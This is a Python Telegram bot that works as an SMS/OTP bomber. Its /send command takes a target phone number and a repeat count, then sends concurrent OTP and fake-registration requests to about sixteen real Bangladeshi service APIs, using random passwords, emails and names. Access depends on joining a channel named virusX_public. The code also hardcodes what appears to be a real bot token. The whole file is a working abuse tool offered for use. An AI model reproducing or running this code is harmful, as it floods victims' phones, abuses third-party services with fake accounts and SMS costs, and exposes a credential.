import requests
import random
import string
import threading
import time
from concurrent.futures import ThreadPoolExecutor
from telegram.ext import Updater, CommandHandler
from telegram import InlineKeyboardButton, InlineKeyboardMarkup
from telegram.error import Unauthorized

# -------- Channel username --------
CHANNEL_USERNAME = "@YourChannelUsername"  # <-- আপনার চ্যানেলের username এখানে দিন

# -------- Random string generator --------
def random_string(pattern):
    result = ''
    for char in pattern:
        if char == '?n':
            result += str(random.randint(0, 9))
        elif char == '?l':
            result += random.choice(string.ascii_lowercase)
        elif char == '?i':
            result += random.choice(string.ascii_letters + string.digits)
    return result

# -------- Request sender --------
def send_request(url, method, headers, data=None):
    try:
        if method == "POST":
            response = requests.post(url, headers=headers, json=data, timeout=10)
        else:
            response = requests.get(url, headers=headers, timeout=10)
        return response
    except:
        return None

# -------- APIs --------
def api_1(number, pgen, egen, did, name):
    url = "https://core.easy.com.bd/api/v1/registration"
    headers = {"Content-Type": "application/json"}
    data = {
        "password": pgen,
        "password_confirmation": pgen,
        "device_key": did,
        "name": name,
        "mobile": number,
        "email": f"{egen}info@gmail.com"
    }
    return send_request(url, "POST", headers, data)

def api_2(number):
    url = "https://training.gov.bd/backoffice/api/user/sendOtp"
    headers = {"Content-Type": "application/json"}
    data = {"mobile": number}
    return send_request(url, "POST", headers, data)

def api_3(number):
    url = "https://auth.qcoom.com/api/v1/otp/send"
    headers = {"Content-Type": "application/json"}
    data = {"mobileNumber": f"+88{number}"}
    return send_request(url, "POST", headers, data)

def api_4(number):
    url = "https://api.apex4u.com/api/auth/login"
    headers = {
        "Accept-Encoding": "gzip",
        "Connection": "Keep-Alive",
        "Content-Type": "application/json; charset=utf-8",
        "Host": "api.apex4u.com",
        "User-Agent": "okhttp/3.9.1"
    }
    data = {"phoneNumber": number}
    return send_request(url, "POST", headers, data)

def api_5(number):
    url = "https://api.osudpotro.com/api/v1/users/send_otp"
    headers = {
        "Accept-Encoding": "gzip",
        "Connection": "Keep-Alive",
        "Content-Type": "application/json; charset=utf-8",
        "Host": "api.osudpotro.com",
        "User-Agent": "okhttp/3.9.1"
    }
    data = {"os": "web", "mobile": f"+88-{number}", "language": "en", "deviceToken": "web"}
    return send_request(url, "POST", headers, data)

def api_6(number):
    url = "https://api.busbd.com.bd/api/auth"
    headers = {"Content-Type": "application/json"}
    data = {"phone": f"+88{number}"}
    return send_request(url, "POST", headers, data)

def api_7(number):
    url = "https://bkshopthc.grameenphone.com/api/v1/fwa/request-for-otp"
    headers = {"Content-Type": "application/json"}
    data = {"phone": number, "language": "en", "email": ""}
    return send_request(url, "POST", headers, data)

def api_8(number):
    url = "https://app.deshal.net/api/auth/login"
    headers = {"Content-Type": "application/json"}
    data = {"phone": number}
    return send_request(url, "POST", headers, data)

def api_9(number):
    url = "https://api-dynamic.chorki.com/v2/auth/login?country=BD&platform=web&language=en"
    headers = {"Content-Type": "application/json"}
    data = {"number": f"+88{number}"}
    return send_request(url, "POST", headers, data)

def api_10(number, pgen, egen, name):
    url = "https://regalfurniturebd.com/api/auth/register"
    headers = {"Content-Type": "application/json"}
    data = {
        "emergency_contact_number": number,
        "password_confirmation": pgen,
        "address": "",
        "address_1": "Dhaka,bd,ch",
        "address_2": "My,won,home",
        "telephone": number,
        "agree": True,
        "device_name": "web_browser",
        "password": pgen,
        "district": "Outside Dhaka",
        "post_code": "200",
        "name": name,
        "company": "dhaka",
        "email": f"{egen}@gmail.com"
    }
    return send_request(url, "POST", headers, data)

def api_11(number):
    url = "https://da-api.robi.com.bd/da-nll/otp/send"
    headers = {"Content-Type": "application/json"}
    data = {"msisdn": number}
    return send_request(url, "POST", headers, data)

def api_12(number):
    url = "https://api.shikho.com/public/activity/otp"
    headers = {"Content-Type": "application/json"}
    data = {"phone": number, "intent": "ap-discount-request"}
    return send_request(url, "POST", headers, data)

def api_13(number):
    url = "https://api.garibookadmin.com/api/v3/user/login"
    headers = {"Content-Type": "application/json"}
    data = {"recaptcha_token": "garibookcaptcha", "mobile": number, "channel": "web"}
    return send_request(url, "POST", headers, data)

def api_14(number):
    url = "https://api.pathao.com/v2/auth/register"
    headers = {"Content-Type": "application/json"}
    data = {"country_prefix": "880", "national_number": number[1:], "country_id": 1}
    return send_request(url, "POST", headers, data)

def api_15(number):
    url = "https://fundesh.com.bd/api/auth/generateOTP?service_key="
    headers = {"Accept": "*/*"}
    data = {"msisdn": number[1:]}
    return send_request(url, "POST", headers, data)

def api_16(number):
    url = "https://web.hishabee.business/auth"
    headers = {"User-Agent": "Mozilla/5.0"}
    response = send_request(url, "GET", headers)

# -------- Channel Check --------
def is_member(update, context):
    user_id = update.effective_user.id
    try:
        member = context.bot.get_chat_member("@virusX_public" , user_id)
        return member.status in ["member", "administrator", "creator"]
    except:
        return False

def force_subscribe(update, context):
    keyboard = [
        [InlineKeyboardButton("🔗 Join Channel", url=f"https://t.me/virusX_public")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    update.message.reply_text(
        "❌ প্রথমে আমাদের চ্যানেলে join করুন তারপর আবার চেষ্টা করুন।",
        reply_markup=reply_markup
    )
    return False

# -------- Processing function --------
def process_number(number, amount):
    apis = [api_2, api_3, api_4, api_5, api_6, api_7, api_8, api_9, api_10,
            api_11, api_12, api_13, api_14, api_15, api_16]
    success_count = 0
    for _ in range(amount):
        pgen = random_string("?n?n?n?n?n?n?n?n?n?n?n?n")
        egen = random_string("?n?n?n?n?n?n?n?n")
        did = random_string("?i" * 32)
        name = random_string("?l?l?l?l?l?l")

        with ThreadPoolExecutor(max_workers=10) as executor:
            futures = []
            futures.append(executor.submit(api_1, number, pgen, egen, did, name))
            for api in apis:
                futures.append(executor.submit(api, number))
            for future in futures:
                result = future.result()
                if result and result.status_code == 200:
                    success_count += 1
        time.sleep(1)
    return success_count

# -------- Telegram Bot Handlers --------
def start(update, context):
    if not is_member(update, context):
        return force_subscribe(update, context)
    update.message.reply_text("👋 Welcome! কেমন আছেন ?\n\n/send <number> <amount>\n\nExample:\n/send 01XXXXXXXX 3")

def send(update, context):
    if not is_member(update, context):
        return force_subscribe(update, context)
    try:
        number = context.args[0]
        amount = int(context.args[1])
    except:
        update.message.reply_text("❌ Usage: /send <number> <amount>")
        return

    update.message.reply_text(f"🚀 Sending OTP requests to {number} ... Please wait.")

    def run():
        count = process_number(number, amount)
        update.message.reply_text(f"✅ Done! Successfully sent {count} requests to {number}")

    threading.Thread(target=run).start()

def main():
    TOKEN = "8479097498:AAFi5kZz9L2s7OlZrdL6J4q1INWhRFKgA2k"  # <-- BotFather থেকে পাওয়া টোকেন বসান
    updater = Updater(TOKEN, use_context=True)
    dp = updater.dispatcher

    dp.add_handler(CommandHandler("start", start))
    dp.add_handler(CommandHandler("send", send))

    updater.start_polling()
    updater.idle()

if __name__ == "__main__":
    main()
